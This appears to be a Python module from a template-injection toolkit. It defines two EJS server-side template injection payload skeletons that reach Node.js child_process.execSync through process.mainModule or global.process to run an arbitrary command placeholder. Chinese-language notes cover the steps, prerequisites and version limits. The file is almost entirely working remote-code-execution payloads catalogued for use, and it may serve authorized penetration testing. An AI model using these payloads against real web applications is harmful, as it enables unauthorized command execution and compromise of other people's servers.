"""EJS object-chain skeletons."""

from __future__ import annotations

from .base import chain

CHAINS = (
    chain(
        id="ejs-child-process",
        engine="ejs",
        name="EJS process.mainModule→child_process",
        category="rce",
        chain_skeleton="<%= process.mainModule.require('child_process').execSync('{CMD}') %>",
        entry_object="process.mainModule",
        steps=(
            "从 process.mainModule 取得主模块",
            "require('child_process')",
            "execSync('{CMD}') 同步执行并返回输出",
        ),
        engine_version="EJS 3.x；Node.js（旧版 mainModule 可用）",
        prerequisites=("EJS 模板内可访问 process", "process.mainModule 存在", "child_process 未被策略禁用"),
        limitations="EJS 默认不是沙箱；Node.js 新版本/ESM 项目可能移除 process.mainModule，或应用在受限 vm 中渲染。",
        placeholder_names=("CMD",),
        risk_note="EJS 直接执行模板内 JavaScript；process.mainModule 的可达性随 Node.js 版本与模块系统变化。",
    ),
    chain(
        id="ejs-global-process",
        engine="ejs",
        name="EJS global.process→child_process",
        category="rce",
        chain_skeleton="<%= global.process.mainModule.require('child_process').execSync('{CMD}') %>",
        entry_object="global.process",
        steps=(
            "从 global.process 取得进程对象（绕过局部 process 变量缺失）",
            "mainModule.require('child_process')",
            "execSync('{CMD}')",
        ),
        engine_version="EJS 3.x；Node.js",
        prerequisites=("global 可访问", "process.mainModule 存在", "child_process 未被禁用"),
        limitations="与局部 process 链同类；若 global 被屏蔽、mainModule 不存在或 EJS 在隔离 vm 中运行则不适用。",
        placeholder_names=("CMD",),
        risk_note="用 global.process 替代局部 process；仍依赖 Node.js mainModule 与 child_process 可达。",
    ),
)

__all__ = ["CHAINS"]
